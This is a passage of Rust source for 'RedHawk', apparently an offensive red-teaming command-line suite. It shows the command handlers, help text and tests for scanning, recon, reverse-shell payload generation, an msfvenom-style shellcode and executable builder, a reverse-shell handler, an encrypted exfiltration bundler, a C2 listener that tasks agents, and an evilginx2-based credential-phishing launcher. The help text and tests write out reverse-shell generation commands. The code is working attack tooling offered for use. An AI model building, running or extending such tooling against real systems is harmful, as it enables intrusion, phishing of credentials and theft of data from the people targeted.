    store::append_history(
        "scan",
        &opts.args.join(","),
        &format!("{} host(s), {} open port(s)", results.len(), results.iter().map(|r| r.open_port_count).sum::<usize>()),
    );
    let text = if opts.json {
        if results.len() == 1 {
            as_json(&results[0])?
        } else {
            as_json(&results)?
        }
    } else if results.is_empty() {
        format!("no hosts up ({} target(s))\n", opts.args.len())
    } else {
        nmap::format_all(&results)
    };
    emit(opts, text)
}

fn recon(opts: &Opts) -> Result<String> {
    let target = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk recon <domain|ip>"))?;
    if opts.args.len() > 1 {
        bail!("recon takes one target");
    }
    let mut result = recon::run_all(target);
    if opts.ct {
        let ct = recon::ct_lookup(target);
        result.ct_subdomains = ct.subdomains;
        result.ct_error = ct.error;
    }
    store::append_history(
        "recon",
        target,
        &format!(
            "{} addresses, {} subdomains, {} CT subdomains",
            result.addresses.len(),
            result.subdomains.len(),
            result.ct_subdomains.len()
        ),
    );
    let text = if opts.json {
        as_json(&result)?
    } else {
        recon::format(&result)
    };
    emit(opts, text)
}

fn web(opts: &Opts) -> Result<String> {
    let url = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk web [options] <url>   (-r wordlist)"))?;
    if opts.args.len() > 1 {
        bail!("web takes one URL");
    }
    let threads = opts.threads.unwrap_or(16).max(1);
    let report = match &opts.dirs {
        Some(wordlist) => webscan::brute(url, wordlist, threads)?,
        None => webscan::check(url)?,
    };
    store::append_history(
        "web",
        url,
        &format!("{} findings / {} checks", report.findings.len(), report.checked),
    );
    let text = if opts.json {
        as_json(&report)?
    } else {
        webscan::format(&report)
    };
    emit(opts, text)
}

fn tls_cmd(opts: &Opts) -> Result<String> {
    let target = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk tls <host[:port]>"))?;
    if opts.args.len() > 1 {
        bail!("tls takes one host[:port]");
    }
    let report = tls::audit(target)?;
    store::append_history(
        "tls",
        target,
        &format!(
            "{} {}",
            report.protocol.as_deref().unwrap_or("unknown"),
            report.cipher.as_deref().unwrap_or("unknown")
        ),
    );
    let text = if opts.json {
        as_json(&report)?
    } else {
        tls::format(&report)
    };
    emit(opts, text)
}

fn ct_cmd(opts: &Opts) -> Result<String> {
    let domain = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk ct <domain>"))?;
    if opts.args.len() > 1 {
        bail!("ct takes one domain");
    }
    let result = recon::ct_lookup(domain);
    store::append_history(
        "ct",
        domain,
        &format!("{} subdomains", result.subdomains.len()),
    );
    if let Some(err) = &result.error {
        if opts.json {
            return emit(opts, as_json(&result)?);
        }
        bail!("{err}");
    }
    let text = if opts.json {
        as_json(&result)?
    } else {
        recon::format_ct(&result)
    };
    emit(opts, text)
}

/// Take `lhost`/`lport` from flags, falling back to trailing positionals so
/// `redhawk payload bash 10.0.0.5 4444` keeps working.
fn shell_target(opts: &mut Opts, usage: &str) -> Result<(String, u16)> {
    let lhost = match opts.lhost.clone() {
        Some(h) => h,
        None if !opts.args.is_empty() => opts.args.remove(0),
        None => bail!("{usage}"),
    };
    let lport = match opts.lport {
        Some(p) => p,
        None if !opts.args.is_empty() => {
            opts.args.remove(0).parse().context("lport must be a number")?
        }
        None => bail!("{usage}"),
    };
    if lport == 0 {
        bail!("lport must be 1-65535");
    }
    Ok((lhost, lport))
}

fn payload_cmd(opts: &mut Opts) -> Result<String> {
    let usage = "usage: redhawk payload <kind> -l <lhost> -P <lport> [-o file] [--obfuscate base64|reverse]";
    let kind = match opts.payload.clone() {
        Some(k) => k,
        None if !opts.args.is_empty() => opts.args.remove(0),
        None => bail!("{usage}\nkinds: {}", payload::KINDS.join(", ")),
    };
    let (lhost, lport) = shell_target(opts, usage)?;
    let mut text = payload::generate(&kind, &lhost, lport)?;
    if let Some(method) = &opts.obfuscate {
        text = payload::obfuscate(&text, method)?;
    }
    store::append_history("payload", &lhost, &kind);
    if opts.json {
        let doc = serde_json::json!({
            "kind": kind,
            "lhost": lhost,
            "lport": lport,
            "payload": text,
        });
        return emit(opts, as_json(&doc)?);
    }
    emit(opts, text)
}

/// Resolve host/port from flags or positionals. Positional order is
/// `<lhost> <lport>` when both are needed, or a lone `<lport>` for bind
/// payloads. Constant payloads need neither.
fn msf_target(opts: &mut Opts, need_host: bool, need_port: bool, usage: &str) -> Result<(String, u16)> {
    let mut lhost = opts.lhost.take();
    let mut lport = opts.lport.take();
    let host_given = lhost.is_some() || opts.ahost.is_some() || opts.rhost.is_some();
    if need_host && !host_given && !opts.args.is_empty() {
        lhost = Some(opts.args.remove(0));
    }
    if need_port && lport.is_none() && !opts.args.is_empty() {
        lport = Some(
            opts.args
                .remove(0)
                .parse()
                .context("lport must be a number")?,
        );
    }
    if !opts.args.is_empty() {
        bail!("unexpected argument: {} ({usage})", opts.args[0]);
    }
    if need_host && !host_given && lhost.is_none() {
        bail!("{usage}");
    }
    let lport = match lport {
        Some(p) if need_port && p == 0 => bail!("lport must be 1-65535"),
        Some(p) => p,
        None if need_port => bail!("{usage}"),
        None => 0,
    };
    let lhost = lhost.unwrap_or_else(|| "0.0.0.0".to_string());
    Ok((lhost, lport))
}

fn msf_list() -> String {
    let mut supported = Vec::new();
    let mut unsupported = Vec::new();
    for p in redhawk_msf::payloads() {
        if p.supported {
            supported.push(format!("  {}", p.name));
        } else {
            unsupported.push(format!("  {:<44} {}", p.name, p.reason));
        }
    }
    let staged: Vec<String> = redhawk_msf::staged_names()
        .map(|n| format!("  {n}"))
        .collect();
    format!(
        "supported payloads ({})\n{}\nstaged shell payloads ({})\n{}\nunsupported payloads ({})\n{}",
        supported.len(),
        supported.join("\n"),
        staged.len(),
        staged.join("\n"),
        unsupported.len(),
        unsupported.join("\n")
    )
}

fn msfvenom(opts: &mut Opts) -> Result<String> {
    if opts.list_payloads {
        if !opts.args.is_empty()
            || opts.lhost.is_some()
            || opts.lport.is_some()
            || opts.payload.is_some()
            || opts.format.is_some()
            || opts.output.is_some()
            || opts.ports.is_some()
            || opts.top.is_some()
            || opts.timing.is_some()
            || opts.threads.is_some()
            || opts.timeout_ms.is_some()
            || !opts.nmap_args.is_empty()
            || opts.profile.is_some()
            || opts.dirs.is_some()
            || opts.token.is_some()
            || opts.obfuscate.is_some()
            || opts.exitfunc.is_some()
            || opts.cmd.is_some()
            || opts.tag.is_some()
            || opts.shell.is_some()
            || opts.argv0.is_some()
            || opts.rhost.is_some()
            || opts.ahost.is_some()
            || opts.cport.is_some()
            || opts.scopeid.is_some()
            || opts.shellpath.is_some()
            || opts.dll.is_some()
            || opts.ct
            || opts.encoder.is_some()
            || opts.json
            || opts.decrypt
        {
            bail!("-L/--list takes no other options or arguments");
        }
        return Ok(msf_list());
    }
    let usage = "usage: redhawk msfvenom [-l <lhost>] [-P <lport>] [-p payload] [-F format] [-o <file>] [payload options]   (use -L to list payloads)";
    let name = opts
        .payload
        .clone()
        .unwrap_or_else(|| redhawk_msf::DEFAULT_PAYLOAD.to_string());
    redhawk_msf::check(&name)?;
    if opts.lhost.is_some() && !redhawk_msf::accepts_host(&name) {
        bail!("-l is not used by payload {name}");
    }
    if opts.lport.is_some() && !redhawk_msf::accepts_port(&name) {
        bail!("-P is not used by payload {name}");
    }
    let (lhost, lport) = msf_target(
        opts,
        redhawk_msf::requires_host(&name),
        redhawk_msf::requires_port(&name),
        usage,
    )?;
    let fmt = opts
        .format
        .clone()
        .unwrap_or_else(|| redhawk_msf::default_format(&name).to_string())
        .to_ascii_lowercase();
    let ro = redhawk_msf::Options {
        lhost,
        lport,
        rhost: opts.rhost.clone(),
        ahost: opts.ahost.clone(),
        cport: opts.cport,
        cmd: opts.cmd.clone(),
        exitfunc: opts.exitfunc.clone(),
        tag: opts.tag.clone(),
        shell: opts.shell.clone(),
        argv0: opts.argv0.clone(),
        dll: opts.dll.clone(),
        scopeid: opts.scopeid,
        shellpath: opts.shellpath.clone(),
        encoder: opts.encoder.clone(),
    };
    match redhawk_msf::build_with(&name, &ro, Some(&fmt))? {
        redhawk_msf::Output::Binary(bytes) => {
            let path = opts.output.clone().ok_or_else(|| {
                anyhow!("-o <file> is required for binary format {fmt} (use a text format such as -F c to print)")
            })?;
            std::fs::write(&path, &bytes).with_context(|| format!("write {path}"))?;
            store::append_history(
                "msfvenom",
                &ro.lhost,
                &format!("{name} ({fmt}) -> {path} ({} bytes)", bytes.len()),
            );
            if opts.json {
                let doc = serde_json::json!({
                    "payload": name,
                    "format": fmt,
                    "path": path,
                    "bytes": bytes.len(),
                });
                return as_json(&doc);
            }
            Ok(format!("wrote {path} ({name}, {fmt}, {} bytes)", bytes.len()))
        }
        redhawk_msf::Output::Text(text) => {
            store::append_history("msfvenom", &ro.lhost, &format!("{name} ({fmt})"));
            if opts.json {
                let doc = serde_json::json!({
                    "payload": name,
                    "format": fmt,
                    "output": text,
                });
                return emit(opts, as_json(&doc)?);
            }
            emit(opts, text)
        }
    }
}

/// Drop an unquoted `#` comment that starts a line or follows whitespace.
fn strip_comment(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut prev_space = true;
    for (i, ch) in line.char_indices() {
        match quote {
            Some(q) if ch == q => quote = None,
            Some(_) => {}
            None if ch == '"' || ch == '\'' => quote = Some(ch),
            None if ch == '#' && (i == 0 || prev_space) => return &line[..i],
            None => {}
        }
        prev_space = ch.is_whitespace();
    }
    line
}

fn handler(opts: &mut Opts) -> Result<String> {
    let usage = "usage: redhawk handler [-p payload] -l <lhost> -P <lport>";
    let (lhost, lport) = shell_target(opts, usage)?;
    let stage = match &opts.payload {
        Some(name) => redhawk_msf::stage_for(name)?,
        None => None,
    };
    redhawk_msf::run_handler_stage(&lhost, lport, stage)?;
    Ok(String::new())
}

fn listener(opts: &mut Opts) -> Result<String> {
    let usage = "usage: redhawk listener -l <lhost> -P <lport> [-p payload] [-o file.rc]";
    let (lhost, lport) = shell_target(opts, usage)?;
    let name = opts.payload.as_deref().unwrap_or(payload::DEFAULT_MSF_HANDLER);
    let script = payload::msf_handler(name, &lhost, lport)?;
    if opts.json {
        let doc = serde_json::json!({
            "payload": name,
            "lhost": lhost,
            "lport": lport,
            "script": script,
        });
        return emit(opts, as_json(&doc)?);
    }
    emit(opts, script)
}

fn exfil_cmd(opts: &Opts) -> Result<String> {
    let path = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk exfil <dir|archive> [-d] [-o file]"))?;
    let out = if opts.decrypt {
        exfil::decrypt(path, opts.output.as_deref())?
    } else {
        exfil::package_dir(path, opts.output.as_deref())?
    };
    let size = std::fs::metadata(&out).map(|m| m.len()).unwrap_or(0);
    store::append_history("exfil", path, &format!("{} ({} bytes)", out.display(), size));
    if opts.json {
        let doc = serde_json::json!({
            "input": path,
            "decrypt": opts.decrypt,
            "output": out.display().to_string(),
            "bytes": size,
        });
        return as_json(&doc);
    }
    Ok(format!("{} ({} bytes)", out.display(), size))
}

/// Parse `PORT`, `HOST:PORT` or `[v6]:PORT`. A bare IPv6 literal has no port
/// separator, so it is rejected instead of being read as host `:` port `1`.
pub fn split_hostport(spec: &str) -> Option<(String, u16)> {
    let spec = spec.trim();
    if spec.is_empty() {
        return None;
    }
    if let Some(rest) = spec.strip_prefix('[') {
        let (host, port) = rest.split_once("]:")?;
        return Some((host.to_string(), port.parse().ok()?));
    }
    if spec.chars().all(|c| c.is_ascii_digit()) {
        return Some(("127.0.0.1".to_string(), spec.parse().ok()?));
    }
    let (host, port) = spec.rsplit_once(':')?;
    if host.is_empty() || host.ends_with(':') {
        return None;
    }
    Some((host.to_string(), port.parse().ok()?))
}

fn c2_cmd(opts: &Opts) -> Result<String> {
    let (host, port) = match (&opts.lhost, opts.lport) {
        (Some(host), Some(port)) => (host.clone(), port),
        (host_flag, port_flag) => {
            let (spec_host, spec_port) = match opts.args.first() {
                Some(spec) => split_hostport(spec)
                    .ok_or_else(|| anyhow!("c2: use PORT, HOST:PORT or [v6]:PORT"))?,
                None => ("127.0.0.1".to_string(), 8080),
            };
            (host_flag.clone().unwrap_or(spec_host), port_flag.unwrap_or(spec_port))
        }
    };
    let host = host.trim_start_matches('[').trim_end_matches(']').to_string();
    c2::run_blocking(&host, port, opts.token.clone())?;
    Ok("c2 stopped".to_string())
}

/// Split a console line into tokens, honouring single and double quotes.
pub fn split(line: &str) -> Result<Vec<String>> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    let mut started = false;
    for ch in line.chars() {
        match quote {
            Some(q) if ch == q => quote = None,
            Some(_) => current.push(ch),
            None if ch == '"' || ch == '\'' => {
                quote = Some(ch);
                started = true;
            }
            None if ch.is_whitespace() => {
                if started || !current.is_empty() {
                    tokens.push(std::mem::take(&mut current));
                    started = false;
                }
            }
            None => current.push(ch),
        }
    }
    if quote.is_some() {
        bail!("unbalanced quote: close the `\"` or `'` quote");
    }
    if started || !current.is_empty() {
        tokens.push(current);
    }
    Ok(tokens)
}

pub const BANNER: &str = "\
██████╗ ███████╗██████╗ ██╗  ██╗ █████╗ ██╗    ██╗██╗  ██╗
██╔══██╗██╔════╝██╔══██╗██║  ██║██╔══██╗██║    ██║██║ ██╔╝
██████╔╝█████╗  ██║  ██║███████║███████║██║ █╗ ██║█████╔╝
██╔══██╗██╔══╝  ██║  ██║██╔══██║██╔══██║██║███╗██║██╔═██╗
██║  ██║███████╗██████╔╝██║  ██║██║  ██║╚███╔███╔╝██║  ██╗
╚═╝  ╚═╝╚══════╝╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝ ╚══╝╚══╝ ╚═╝  ╚═╝";

pub fn banner() -> String {
    banner_colored(std::io::stdout().is_terminal())
}

fn banner_colored(color: bool) -> String {
    let art = if color {
        format!("\x1b[1;31m{BANNER}\x1b[0m")
    } else {
        BANNER.to_string()
    };
    format!(
        "{art}\nRedHawk {} - offensive red teaming suite\n+ -- --=[ {} payloads ]=-- --+\n+ -- --=[ type `help` for commands, `quit` to exit ]=-- --+",
        env!("CARGO_PKG_VERSION"),
        redhawk_msf::payloads().filter(|p| p.supported).count()
    )
}

pub const HELP: &str = "\
USAGE
  redhawk                          interactive console
  redhawk <command> [options] <target...>

COMMANDS
  ports      native TCP connect scan, in-process (default for a bare target)
  scan       nmap-backed scan: version, scripts, OS, UDP
  recon      whois + DNS + subdomain sweep (--ct adds crt.sh)
  web        nikto-style checks, tech fingerprint, optional directory brute-force
  tls        TLS audit: protocols, cipher, certificate, chain, ALPN
  ct         certificate transparency subdomains via crt.sh
  payload    reverse shells
  msfvenom   native msfvenom replacement: generate shellcode/ELF/EXE/DLL/service
  listener   print a Metasploit multi/handler resource script
  handler    native reverse-shell handler (binds and bridges to your terminal)
  exfil      gzip + AES-256-GCM bundle
  services   nmap-services lookup
  profiles   list nmap scan profiles
  c2         token-gated HTTP listener (CLI: c2 [host:port] -k token)
  run        execute commands from a script file (one command per line, # comments)
  config     view or set defaults (threads, timeout, timing, top)
  completions  shell completion script: bash, zsh, fish, powershell
  phish      launch RedHawk Phish (evilginx2 fork): redhawk phish [flags]
  banner     print the RedHawk banner
  clear      clear the screen
  quit       leave the console

TARGET OPTIONS
  -p <spec>     ports: 22,80 · 1-1024 · - (all)        ports, scan
  --top <n>     nmap top-ports count (default 1000)     ports, scan
  -T <0-5>      timing template: threads + timeout      ports, scan
  -t <n>        threads                                 ports, scan, web
  -w <ms>       connect timeout                         ports
  -r <file>     wordlist for directory brute-force      web
  --ct          include certificate transparency lookup recon

SCAN SWITCHES (nmap engine, long forms in parentheses)
  -sT (--connect)  -sS (--syn)  -sV (--service)  -sU (--udp)
  -sC (--scripts)  -A (--aggressive)  -O (--os)  -Pn (--no-ping)
  -sn (--discovery)  -f (--fragment)  -n (--no-dns)
  --script <category>   --profile <id>   --args \"<raw nmap flags>\"

OUTPUT
  -j, --json    JSON
  -o <file>     write the report to a file

PAYLOADS AND C2
  payload <kind> -l <lhost> -P <lport> [-o file] [--obfuscate base64|reverse]
  msfvenom [-l <lhost>] [-P <lport>] [-p payload] [-F format] [-e encoder] [-o <file>] [payload options]
  msfvenom -L, --list   list supported/unsupported Metasploit payloads
  listener -l <lhost> -P <lport> [-p payload] [-o file.rc]
  handler [-p payload] -l <lhost> -P <lport>
  msfvenom payloads: 137 native Metasploit 6.5.9 payloads verified byte-for-byte
    (linux/bsd/osx/solaris/windows/aix shell reverse/bind/find/exec,
    cmd/unix|windows script payloads, ...); plus 2 Linux staged shell payloads
    (linux/x64/shell/reverse_tcp, linux/x86/shell/reverse_tcp) whose stage the
    native handler sends when given the same -p; 188 unsupported with reasons
    (meterpreter, PowerShell, python/ruby/php/nodejs/java generators, ...)
  msfvenom options: --exitfunc process|thread|seh|none  --cmd <command>
    --tag <tag>  --shell <path>  --argv0 <name>  --rhost <ip>  --ahost <ip>
    --cport <port>  --scopeid <n>  --dll <path>  --shellpath <path>
    -e/--encoder xor:<byte>|rc4:<passphrase>  (byte transform only, no decoder
    stub; raw and text formats; not AV evasion; rejected for binary containers)
    options not read by the chosen payload are rejected
  msfvenom formats: raw, elf, exe, exe-service, dll, c, csharp, python, bash, hex, base64
    binary containers (raw/elf/exe/exe-service/dll) require -o; exe and
    exe-service and dll accept windows/x64 and windows (x86) payloads;
    -l/-P omitted when payload does not need them (bind payloads ignore -l);
    default format is exe for windows/x64, raw for 32-bit windows, elf for
    linux/x64 and linux/x86, raw otherwise
  handler lhost must be an IP (0.0.0.0 for all interfaces); Ctrl+C stops it
  tls <host[:port]>: uses openssl when installed, otherwise curl fallback
  c2 [host:port] [-l host] [-P port] [-k token]

CONSOLE C2
  c2 start [host:port] [-l host] [-P port] [-k token]
  c2 stop | status | agents | tasks | run <agent|all> <command>

PHISH (evilginx2 fork; `redhawk phish [flags]` opens its own console)
  redhawk phish [-p dir] [-t dir] [-c dir] [-debug] [-developer] [-v]
  -p <dir>       phishlets directory (default: ./phishlets next to binary)
  -t <dir>       HTML redirectors directory
  -c <dir>       config + CA directory (default: ~/.redhawk-phish)
  -debug         verbose log
  -developer     self-signed certs, no ACME
  -v             print version
  console: type `help` inside it (phishlets, lures, sessions, config,
  blacklist, proxy, ...)

EXAMPLES
  redhawk 10.0.0.5
  redhawk -sV -p 1-1024 10.0.0.5
  redhawk ports -p- -T5 10.0.0.5
  redhawk scan -sV -sC --top 500 10.0.0.5
  redhawk web -r words.txt https://lab.local
  redhawk tls example.com
  redhawk recon --ct example.com
  redhawk payload bash -l 10.0.0.5 -P 4444
  redhawk msfvenom -l 10.0.0.5 -P 4444 -p linux/x64/shell_reverse_tcp -F elf -o shell.elf
  redhawk handler -l 0.0.0.0 -P 4444
  redhawk run recon.rh
  redhawk completions bash
  redhawk phish -developer

  Options follow the command word; a bare target runs `ports`.
  `?` and `help` print this text.";

#[cfg(test)]
mod tests {
    use super::*;

    fn toks(line: &str) -> Vec<String> {
        split(line).unwrap()
    }

    fn command(line: &str) -> &'static str {
        let tokens = toks(line);
        route(&tokens).0
    }

    #[test]
    fn bare_target_defaults_to_the_native_scanner() {
        assert_eq!(command("10.0.0.5"), "ports");
        assert_eq!(command("-p 22,80 10.0.0.5"), "ports");
        assert_eq!(command("-p- -T5 10.0.0.5"), "ports");
    }

    #[test]
    fn nmap_switches_default_to_the_nmap_engine() {
        assert_eq!(command("-sV 10.0.0.5"), "scan");
        assert_eq!(command("-sU -p 53 10.0.0.5"), "scan");
        assert_eq!(command("--script vuln 10.0.0.5"), "scan");
        assert_eq!(command("nmap 10.0.0.5"), "scan");
        assert_eq!(command("portscan 10.0.0.5"), "ports");
        // A flag after the target still promotes the line.
        assert_eq!(command("10.0.0.5 -sV"), "scan");
        assert_eq!(command("10.0.0.5 -Pn"), "ports");
    }

    #[test]
    fn glued_and_separate_values_parse_alike() {
        let a = parse("ports", &toks("-p22,80 -T5 -j 10.0.0.5")).unwrap();
        let b = parse("ports", &toks("-p 22,80 -T5 -j 10.0.0.5")).unwrap();
        assert_eq!(a.ports, b.ports);
        assert_eq!(a.ports.as_deref(), Some("22,80"));
        assert_eq!(a.timing, Some(5));
        assert!(a.json);
        assert_eq!(a.args, vec!["10.0.0.5"]);
        assert_eq!(a.lport, None);
    }

    #[test]
    fn dash_p_is_the_payload_name_for_msf_helpers() {
        let o = parse("msfvenom", &toks("-p linux/x64/shell_reverse_tcp -P 4444 -l 10.0.0.5")).unwrap();
        assert_eq!(o.payload.as_deref(), Some("linux/x64/shell_reverse_tcp"));
        assert_eq!(o.lport, Some(4444));
        assert_eq!(o.lhost.as_deref(), Some("10.0.0.5"));
        let o = parse("ports", &toks("-p 22 10.0.0.5")).unwrap();
        assert_eq!(o.ports.as_deref(), Some("22"));
    }

    #[test]
    fn unknown_options_are_rejected() {
        assert!(parse("ports", &toks("-Z 10.0.0.5")).is_err());
        assert!(parse("ports", &toks("-T9 10.0.0.5")).is_err());
        assert!(parse("ports", &toks("-P 10.0.0.5")).is_err());
    }

    #[test]
    fn long_engine_switches_route_to_the_nmap_engine() {
        assert_eq!(command("--service 10.0.0.5"), "scan");
        assert_eq!(command("--udp -p 53 10.0.0.5"), "scan");
        assert_eq!(command("--discovery 10.0.0.0/24"), "scan");
        assert_eq!(command("--profile vuln 10.0.0.5"), "scan");
        assert_eq!(command("--no-ping 10.0.0.5"), "scan");
    }

    #[test]
    fn flag_only_options_reject_values() {
        assert!(parse("ports", &toks("-jT4 10.0.0.5")).is_err());
        assert!(parse("ports", &toks("--json=1 10.0.0.5")).is_err());
        assert!(parse("ports", &toks("--timing 9 10.0.0.5")).is_err());
    }

    #[test]
    fn options_a_command_does_not_read_are_rejected() {
        let decrypt = parse("ports", &toks("-d 10.0.0.5")).unwrap();
        assert!(check_options("ports", &decrypt).is_err());
        let lhost = parse("ports", &toks("-l 10.0.0.5 10.0.0.6")).unwrap();
        assert!(check_options("ports", &lhost).is_err());
        let service = parse("ports", &toks("-sV 10.0.0.5")).unwrap();
        assert!(check_options("ports", &service).is_err());
        let noop = parse("ports", &toks("-sT -Pn 10.0.0.5")).unwrap();
        assert!(check_options("ports", &noop).is_ok());
        let out = parse("handler", &toks("-l 127.0.0.1 -P 4444 -o x")).unwrap();
        assert!(check_options("handler", &out).is_err());
        let out = parse("msfvenom", &toks("-l 10.0.0.5 -P 4444 -o x.exe")).unwrap();
        assert!(check_options("msfvenom", &out).is_ok());
    }

    #[test]
    fn msf_bind_target_does_not_need_lhost() {
        let mut o = parse("msfvenom", &toks("-p linux/x64/shell_bind_tcp -P 4444")).unwrap();
        assert_eq!(msf_target(&mut o, false, true, "u").unwrap(), ("0.0.0.0".to_string(), 4444));
        let mut o = parse("msfvenom", &toks("-p linux/x64/shell_bind_tcp 4444")).unwrap();
        assert_eq!(msf_target(&mut o, false, true, "u").unwrap(), ("0.0.0.0".to_string(), 4444));
        let mut o = parse("msfvenom", &toks("-p linux/x64/shell_reverse_tcp 10.0.0.5 4444")).unwrap();
        assert_eq!(msf_target(&mut o, true, true, "u").unwrap(), ("10.0.0.5".to_string(), 4444));
        let mut o = parse("msfvenom", &toks("-p linux/x64/shell_reverse_tcp -l 10.0.0.5 4444")).unwrap();
        assert_eq!(msf_target(&mut o, true, true, "u").unwrap(), ("10.0.0.5".to_string(), 4444));
        let mut o = parse("msfvenom", &toks("-p linux/x64/shell_reverse_tcp -P 4444")).unwrap();
        assert!(msf_target(&mut o, true, true, "u").is_err());
        // Constant payloads take no target and reject stray arguments.
        let mut o = parse("msfvenom", &toks("-p osx/armle/vibrate")).unwrap();
        assert_eq!(msf_target(&mut o, false, false, "u").unwrap(), ("0.0.0.0".to_string(), 0));
        let mut o = parse("msfvenom", &toks("-p osx/armle/vibrate 4444")).unwrap();
        assert!(msf_target(&mut o, false, false, "u").is_err());
    }

    #[test]
    fn msf_payload_options_and_listing_parse() {
        let o = parse(
            "msfvenom",
            &toks("-p windows/x64/exec -l 10.0.0.5 -P 4444 --cmd 'calc.exe' --exitfunc thread --tag T1 --shell /bin/sh --argv0 sh --rhost 1.2.3.4 --ahost 1.2.3.5 --cport 5555 --scopeid 7 --dll x.dll"),
        )
        .unwrap();
        assert_eq!(o.cmd.as_deref(), Some("calc.exe"));
        assert_eq!(o.exitfunc.as_deref(), Some("thread"));
        assert_eq!(o.tag.as_deref(), Some("T1"));
        assert_eq!(o.shell.as_deref(), Some("/bin/sh"));
        assert_eq!(o.argv0.as_deref(), Some("sh"));
        assert_eq!(o.rhost.as_deref(), Some("1.2.3.4"));
        assert_eq!(o.ahost.as_deref(), Some("1.2.3.5"));
        assert_eq!(o.cport, Some(5555));
        assert_eq!(o.scopeid, Some(7));
        assert_eq!(o.dll.as_deref(), Some("x.dll"));
        assert!(check_options("msfvenom", &o).is_ok());
        assert!(check_options("ports", &o).is_err());
        assert!(parse("msfvenom", &toks("-L")).unwrap().list_payloads);
        assert!(parse("msfvenom", &toks("--list")).unwrap().list_payloads);
        assert!(parse("msfvenom", &toks("-L1")).is_err());
        assert!(parse("msfvenom", &toks("--list=1")).is_err());
        let h = parse("handler", &toks("-p linux/x64/shell/reverse_tcp -l 127.0.0.1 -P 4444")).unwrap();
        assert_eq!(h.payload.as_deref(), Some("linux/x64/shell/reverse_tcp"));
        assert!(check_options("handler", &h).is_ok());
    }

    #[test]
    fn msfvenom_generates_catalog_payloads_and_rejects_bad_options() {
        let listing = dispatch(&toks("msfvenom -L")).unwrap();
        assert!(listing.contains("supported payloads (137)"));
        assert!(listing.contains("unsupported payloads (188)"));
        assert!(listing.contains("staged shell payloads (2)"));
        assert!(listing.contains("  windows/x64/shell_reverse_tcp"));
        assert!(listing.contains("  linux/x64/shell/reverse_tcp"));
        assert!(listing.contains("meterpreter"));

        let text = dispatch(&toks("msfvenom -p linux/x64/shell_reverse_tcp -l 10.0.0.5 -P 4444 -F c")).unwrap();
        assert!(text.starts_with("unsigned char buf[] ="));
        let text = dispatch(&toks("msfvenom -p windows/x64/exec --cmd calc.exe -F base64")).unwrap();
        assert!(!text.trim().is_empty());
        let text = dispatch(&toks("msfvenom -p linux/x64/shell_find_port -F hex")).unwrap();
        assert!(!text.trim().is_empty());
        assert!(dispatch(&toks("msfvenom -p windows/x64/meterpreter_reverse_tcp -l 1.2.3.4 -P 4444 -F c")).is_err());
        assert!(dispatch(&toks("msfvenom -p windows/x64/shell_reverse_tcp -l 1.2.3.4 -P 4444 --tag nope -F c")).is_err());
        assert!(dispatch(&toks("msfvenom -p windows/x64/shell_reverse_tcp -l 1.2.3.4 -P 4444 --exitfunc nope -F c")).is_err());
        assert!(dispatch(&toks("msfvenom -p osx/armle/vibrate -l 1.2.3.4 -F c")).is_err());
        assert!(dispatch(&toks("msfvenom -p linux/x64/shell_reverse_tcp -l not-an-ip -P 4444 -F c")).is_err());
        assert!(dispatch(&toks("msfvenom -p linux/x64/shell_reverse_tcp -l 10.0.0.5 -P 0 -F c")).is_err());
        let staged = dispatch(&toks("msfvenom -p linux/x64/shell/reverse_tcp -l 10.0.0.5 -P 4444 -F hex")).unwrap();
        assert!(!staged.trim().is_empty());
        let enc = dispatch(&toks("msfvenom -p linux/x64/shell_reverse_tcp -l 10.0.0.5 -P 4444 -e xor:0x41 -F hex")).unwrap();
        assert!(!enc.trim().is_empty());
        assert!(dispatch(&toks("msfvenom -p windows/x64/shell_reverse_tcp -l 10.0.0.5 -P 4444 -e xor:1 -F dll -o x.dll")).is_err());
        assert!(dispatch(&toks("msfvenom -L --rhost 1.2.3.4")).is_err());
        assert!(dispatch(&toks("msfvenom -L -e xor:1")).is_err());
        assert!(dispatch(&toks("msfvenom -L -j")).is_err());
    }

    #[test]
    fn completions_config_and_script_runner() {
        for shell in ["bash", "zsh", "fish", "powershell", "pwsh"] {
            let out = dispatch(&toks(&format!("completions {shell}"))).unwrap();
            assert!(out.contains("redhawk"), "{shell}");
            assert!(out.contains("ports"), "{shell}");
        }
        assert!(dispatch(&toks("completions nope")).is_err());
        assert!(dispatch(&toks("completions")).is_err());
        assert!(validate_config_value("threads", "64").is_ok());
        assert!(validate_config_value("threads", "0").is_err());
        assert!(validate_config_value("timeout", "10").is_err());
        assert!(validate_config_value("timing", "6").is_err());
        assert!(validate_config_value("top", "70000").is_err());
        assert!(validate_config_value("json", "1").is_err());
        let bad = parse("config", &toks("-t 4 threads 128")).unwrap();
        assert!(check_options("config", &bad).is_err());

        let path = std::env::temp_dir().join(format!("redhawk-test-{}.rh", std::process::id()));
        std::fs::write(&path, "# comment\nversion # trailing comment\nservices 22\n\n").unwrap();
        let out = dispatch(&toks(&format!("run \"{}\"", path.display()))).unwrap();
        assert!(out.contains("redhawk "), "{out}");
        assert!(out.contains("22"), "{out}");
        assert_eq!(strip_comment("png --tag \"# not comment\" # comment"), "png --tag \"# not comment\" ");
        for bad in ["quit", "run other.rh", "clear", "phish", "handler -l 127.0.0.1 -P 4444"] {
            std::fs::write(&path, format!("{bad}\n")).unwrap();
            let err = dispatch(&toks(&format!("run \"{}\"", path.display()))).unwrap_err();
            assert!(err.to_string().contains("not allowed"), "{bad}: {err}");
        }
        let _ = std::fs::remove_file(&path);
        assert!(dispatch(&toks("run")).is_err());
    }

    #[test]
    fn banner_prints_ascii_art_and_version() {
        let b = dispatch(&toks("banner")).unwrap();
        assert!(b.starts_with("██████╗"));
        assert!(b.contains(env!("CARGO_PKG_VERSION")));
        assert!(b.contains("137 payloads"));
        assert!(b.contains("type `help`"));
        assert!(banner_colored(true).starts_with("\x1b[1;31m"));
        assert!(banner_colored(false).starts_with("██████╗"));
        assert!(dispatch(&toks("banner -l 1.2.3.4")).is_ok());
    }

    #[test]
    fn errors_suggest_corrections() {
        let e = dispatch(&toks("scna 10.0.0.5")).unwrap_err().to_string();
        assert!(e.contains("unknown command: scna"), "{e}");
        assert!(e.contains("did you mean `scan`"), "{e}");
